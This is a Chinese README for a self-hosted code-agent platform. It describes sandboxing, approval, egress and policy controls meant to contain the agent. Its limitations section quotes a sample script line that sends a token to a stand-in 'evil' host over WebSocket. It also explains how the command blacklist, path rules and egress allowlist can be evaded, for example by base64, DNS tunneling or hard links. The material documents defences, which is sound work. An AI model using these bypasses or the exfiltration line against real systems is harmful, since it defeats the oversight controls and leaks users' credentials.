# perimeter-agent

> 可私有部署的持久 code agent；浏览器与 CLI 是同一会话的展示端。

浏览器 / CLI → 网关内 Pi Durable → 模型网关 → 上游；工具通过 ExecutionEnv 在 local / Docker / Pod 执行。agent 循环、策略、审批、SQLite 和模型凭据留在可信网关；沙箱只拿 git 代理配置。底层四个 Pi 包精确锁定 1.1.0，API 以 node_modules 的源码/类型为准。

## 30 秒跑起来

前置：Node ≥22.19，git。不需要全局安装 pi。

```bash
npm install
node scripts/pi-env-patch.ts apply   # 运行时要求这份 pi-env 补丁
npm run demo
```

打开给出的地址，发送「修复登录超时的 bug」：改源码放行、改 CI 配置拒绝、git push 等人工审批（超时拒绝）。mock 模型经真实模型网关，clone/push 经真实 git 代理；不需要 API key。

```bash
npm test             # 快速单次测试
npm run test:bounded # 受控全量测试（带进程组隔离与 15m 硬超时看护）
npm run test:serial  # 受控真串行全量测试（--test-concurrency=1）
npm run typecheck
npm run attach -- --session <id> --url http://127.0.0.1:8787 --token demo-token --actor demo@local
npm run attach -- --session <id> --url http://127.0.0.1:8787 --bearer <jwt>
npm run gen:deploy
```

网页操作面已适配移动端（iOS Safari / Android Chrome，360–430px）：窄屏 ≤720px 以底部 Tab 切换「对话 / 审计 / 协作」，审批卡常驻置顶托盘并逐秒倒计时，后台新审批可开启系统提醒（已授权的浏览器刷新后保持开启）；owner 可在协作面板按输入的 actor 撤销共享（含尚未连接/离线成员）；会话链接可从状态栏芯片一键复制（只含 `?session=`，不含凭据）。页面可安装为 PWA：手机浏览器「添加到主屏幕」后以独立窗口打开，支持 beforeinstallprompt 的桌面浏览器状态栏出现「安装」按钮；Service Worker 只预缓存同源静态外壳固定白名单（`web/sw-policy.js`，CACHE 版本串与外壳内容摘要绑定，改外壳文件需重算 bump；外壳导航/资源一律从当前版本缓存整版返回；默认 waiting 生命周期——新版本装完等受旧版本控制的页面全部关闭后才激活并清旧缓存，不 skipWaiting/claim，首次安装的首个页面不受控、下次导航才受控；预缓存与缓存缺失的网络请求一律 credentials omit + redirect error 且只收 basic 非重定向响应，部署约束：反代不得对 web 静态路径注入 Set-Cookie），断网时外壳照常打开、状态栏显示「离线」，恢复联网立即重连（断线待发队列照常工作；/auth/*、探针、API、非 GET 与其他一切白名单外请求一律默认网络路径，不缓存不拦截——仅 pathname `/`、`/index.html` 且查询串只含单个合法 session 参数的外壳导航例外，只回落固定外壳绝不写缓存，详见 `docs/implementation/web-pwa.md`）。消息按安全子集富渲染（围栏代码块/行内代码/粗体/列表，自写解析器输出纯文本 token 树，不支持链接图片）；会话忙碌（有任务在跑）时新提交的消息/插话在服务端受理后即以「已受理 · 排队中」灰卡可见（带提交人与原文预览——服务端只随队列前 8 条下发各 ≤2KiB 的文本预览，超长截断标注，其余以「另有 N 条排队」计数提示；轮到放置后自动消失，刷新/重连/网关重启恢复后仍在——数据在 durable 队列里），不再等整条任务链跑完才出现；断线时输入不禁用，提交的 prompt/插话进本页内存待发队列（灰卡可单条取消，刷新即丢，队列满 32 条拒绝入队并提示；在线但本会话快照/增量同步未完成或队列未冲完时提交同样追加队尾，待同步完成后与断线暂存一起锁定原 requestId 按序分批节流发送，每 250ms 至多 4 条以避开服务端每秒 20 条限速，approve 绝不入队）；桌面 Enter 发送、Shift+Enter 换行（IME 组合中不发送），移动端 Enter 换行、按钮发送；上翻阅读不打断，新内容以「↓ 新消息」悬浮按钮提示。

CLI 支持消息、`/steer 文本`、`/approve id allow|deny`、`/abort`。网页地址保留会话 id，刷新/重连在服务端补发窗口内只补缺失增量、否则回退当前快照（游标化轻量重连，携带 lastSeq+Hub epoch，见 `docs/implementation/s5-cursor-reconnect.md`）。会话内置基于职责分离的四眼审批（Two-Person Rule）：角色区分为 owner、editor、approver 与 viewer；owner/editor 可发消息、插话、中止，但严禁审批本人发起的任务（防自批铁律），同一主体换不同凭证亦判定违规；approver 仅负责审批，禁止发起任务与管理 share；审批绑定完整意图 hash（argsHash，原文不泄露）与上下文快照（工作区 HEAD、未提交内容指纹、策略规则 hash 与 ACL 版本），执行前执行双重核验，代码提交、工作区未提交内容变化或成员变更即刻失效。demo 模式兼容既有 `npm run demo`；production 模式严禁默认共享 token 与自报身份，通过 OIDC/JWT（基于 `node:crypto`，支持 RS/ES 签名与 JWKS 轮换）验签，服务端组映射（`resolveScope`）决定 repo/team 访问权限，CLI 支持 `--bearer` 标头握手；浏览器通过 `POST /auth/session` 换取 HttpOnly/Secure/SameSite=Strict Cookie 配合严格 Origin 白名单，状态变更面另有显式 CSRF 第二道（`GET /auth/csrf` 签发与会话绑定的 HMAC 令牌，HTTP 走 `X-Perimeter-CSRF` 头、WS 握手走 `Sec-WebSocket-Protocol`，见 `docs/implementation/s1-csrf-token.md`；未实现 double-cookie；未实现浏览器 Authorization Code+PKCE 交互）。

真实模型：配置 PERIMETER_MODEL_GATEWAY_URL、PERIMETER_MODEL_PROXY_TOKEN、PERIMETER_MODEL，再运行 PERIMETER_DEMO_REAL=1 npm run demo。URL 必须指向模型网关；上游认证在模型网关配置，不进沙箱。eval CLI 同样读取这三个变量，审批默认拒绝，可用 --approve 比较审批成本；报告包含缓存命中率，未跑真实模型基线。

## TNA：按任务委派

网关之上的任务控制面。`npm run tna:demo` 一条命令起完整演示（无需 Docker、网络和凭据）；部署与限制见 [docs/tna/README.md](docs/tna/README.md)。

## 四条铁律

| 铁律 | 落地 | 边界 |
|---|---|---|
| 代码不离开 Data Plane | 审计只记参数 hash；SIEM 白名单 | command/summary 保留命令片段的既有例外；SIEM 默认不导出 |
| 凭据不进沙箱 | 模型调用在网关；local 工具强制 inheritEnv:false；沙箱 HOME 只有 git 配置 | gitProxyToken 与模型/浏览器 token 分离，HOME 在 workspace 外；local 无文件系统隔离 |
| egress 默认拒绝 | 生成 NetworkPolicy 仅放通 git 代理与 DNS | 仍是部署承诺：未 apply；Docker 默认 bridge 不成立，需要 internal 网络 |
| 每次工具调用过策略且留痕 | perimeter beforeTool，抛错 block，网关唯一审计写入者 | bash 路径规则不生效，命令黑名单不是安全边界 |

审批写 durable doc，默认拒绝。网关在审批中途崩溃：旧 pending 过期，恢复 call 阶段重发审批；执行意图已落盘的 unsafe 工具恢复为 interrupted，可能已有部分副作用。SQLite 不支持多进程共用，必须单实例独占；重启首次 attach reopen + resume，空闲关闭但保留 SQLite。

## 目录与约束

```text
src/runtime/   Harness、策略扩展、审批/作者 doc、ExecutionEnv 与模型目录
src/protocol/  自有 v2 类型与唯一事件转换点
src/gateway/   Hub、成员/在场、有界队列、沙箱生命周期
src/policy/    策略引擎
src/audit/     哈希链与 SIEM 白名单
src/modelgw/   上游 allowlist、认证、配额、缓存亲和透传
src/gitproxy/  git 凭据代理
src/evals/     golden task suite
web/           共享 reducer/labels 与零构建操作面
stateRoot/sessions/<id>/  meta.json、session.sqlite
```

运行时依赖白名单由 ws/yaml 扩为四个精确锁定的 Pi 包：持久 agent 在可信网关、远程工具采用 pi-env，这是放宽的理由；新增依赖仍有守卫。进度提交保持默认 100ms，后台压缩开启；易变状态不进入 system section，工具顺序固定，缓存命中率为 cacheRead/(input+cacheRead+cacheWrite)，零分母显示 —。

Docker 参考镜像只装 pi-env daemon。`docker build -t perimeter-sandbox:test -f deploy/sandbox.Dockerfile .`；容器保持只读根、非 root、drop ALL、no-new-privileges、资源上限与独占工作区。生产模式网关强制要求受支持隔离后端（docker 或 kubectl），坚决禁止 LocalBackend、allowLocal 参数绕过或 Docker 默认 bridge 出网；Linux bind mount 属主需与运行 uid/gid 匹配。K8s 创建/回收与静态 schema 已测，本机 OrbStack 集群已实测（W13 集群级 e2e、W15 备份恢复演练、W16 每会话 workspace PVC），生产集群（生产 CNI/存储介质/gVisor）未测；镜像需含 tar，供 kubectl cp git 配置。真实模型通道、生产集群、生产 egress 都未实证；生产网关已支持标准 JWT 验签与 Secure 会话 cookie，并已交付 S2 独立 approver 角色与防自批四眼审批机制；暂未接入真实客户企业 IdP Authorization Code + PKCE / SAML 联邦，亦未做水平扩展、共享 SQLite、Helm、多 SCM、monorepo。

## 边界与已知缺口

**能力边界（不是缺口，是设计上的取舍）：**

- **路径 deny 规则只对带 `path` 参数的非只读工具（write/edit 等）生效。** bash 按命令模式匹配，`echo x > .github/workflows/ci.yml` 在本引擎眼里没有路径，只能靠命令黑名单兜 —— 而黑名单不是安全边界。docker 隔离后端由 `policy.yaml` 派生的只读挂载在 FS 层补齐：确定性子路径（CI、IaC、`.git/config`、`.git/hooks`、`.pi/**`、`AGENTS.md` 等）与通配符条目（`Dockerfile.*`、`*.tf`、`.env.*` 等，对 launch 时已存在的文件展开；之后新建的同类文件只有词法策略与 path-guard，无 FS 面）。clone/init 两条工作区创建路径已由会话层宿主侧 git 创建先于容器启动收口（`Session #cloneOnHost/#initOnHost`）；残余如实：kubectl 流形挂载面已在 pod 模板 + 本机集群 EROFS 实测（W13/W16），生产集群未验证（external_blocked）；bash 经硬链接写透 RO 挂载 inode 在 Linux 上仍可能（见 `tests/protected-paths-docker.test.ts` 的如实记录）、`tests/redteam.test.ts` 里有一条测试专门断言策略引擎本身看不见 bash 路径。
- **只读工具豁免 deny_paths/审批，但凭据文件已被 `deny_reads` 拒绝（B1）。** `read package.json` 这类普通读取仍免审批（避免审批疲劳）；但 `read .env` / `read ~/.aws/credentials` 现在默认 deny（symlink 解析后按真实目标复判；多硬链接常规文件读写一并保守拒，因为另一链接位置无法确证）。这仍是策略层/进程内防线：不是 OS 边界，check-then-use 竞态仍在，bash 依旧看不见路径；强边界=容器只读挂载+敏感文件不挂载（B12 挂载面已在本机集群 EROFS 实测，生产集群未验证）。
- **命令黑名单是启发式，不是安全边界。** shell 的求值方式（变量展开、base64、别名、间接调用）注定它可被绕过。真边界是 egress 默认 deny + 凭据不进沙箱 + 每会话独占沙箱 —— 后两条在 docker 后端下已成立，egress 那条仍取决于部署（见上）。`tests/redteam.test.ts` 里有一条测试**刻意断言黑名单拦不住**。
- **egress allowlist 即便部署了，也只杀掉「直连任意外部主机」这一类外泄。** 生成的策略必须放通 DNS（否则内部主机名都解析不了），DNS 隧道仍然可行；经模型网关的请求体本身也是一条合法外泄通道（凭据检测已在链路上：B3 起生产默认 block —— 完整 body 在任何上游副作用前扫描，高置信凭据 403 拒绝且上游零调用；audit 模式仅限显式获批低敏部署。对照集覆盖历史误报源（commit SHA/base64/UUID/占位符），但**真实误报率未经真实流量验证**，不得宣称零误报；DPA/零留存是外部合同，不因 block 模式视为已满足。携带凭据的出站 fetch（含 GCP 换 token）一律 `redirect:"error"` 逐跳拒绝重定向；hostname allowlist 不防 DNS 重绑定/SSRF，那要靠网络层）。
- **哈希链防的是意外损坏与粗糙篡改，不防有文件写权限的攻击者** —— 那种攻击者能从头重算整条链，也能截断尾部。要升级为防恶意篡改需要外部锚点（链头是纯元数据，可以出 Data Plane），`AuditLog.verify(path, expectedHead)` 已留入口，上报由部署侧接。安全白皮书里必须同口径表述，不要写成「防篡改」。
- **前端渲染的全部内容都是 agent 可控的**（模型输出、工具结果、命令原文）。一律走 `textContent`，不用 `innerHTML`/`eval`，CSP 限同源且 `connect-src` 不含 `ws:`/`wss:` 这类 scheme-source —— 后者匹配任意主机，注入的脚本一句 `new WebSocket("wss://evil/?t="+location.search)` 就能把 URL 里的 token 送走。这些性质由 `tests/web-injection.test.ts` 锁住（`web/` 是零构建原生 JS，类型系统与 lint 都够不着）。
- **PII/secret 检测：生产默认 block（B3），audit 仅限显式获批低敏部署。** 对代码流做正则/熵**改写**仍不做（误伤率高，会直接破坏生成质量）；block=拒绝整次请求，不改写、不透传。扫描器故障/超限 body fail-closed。



## 交接与实现记录

[docs/README.md](docs/README.md) 是全部文档索引与各阶段最终评审入口；[handoff.md](docs/handoff.md) 记录铁律、坑和同步修改纪律；[重构规格 §9](docs/durable-rearchitecture.md#9-实现记录实现者填写) 记录 API 差异与取舍；[review-log.md](docs/review-log.md) 记录提交前审查。流程为实现 → subagent review → 修复 → 测试全绿 → 独立 commit；不 push。
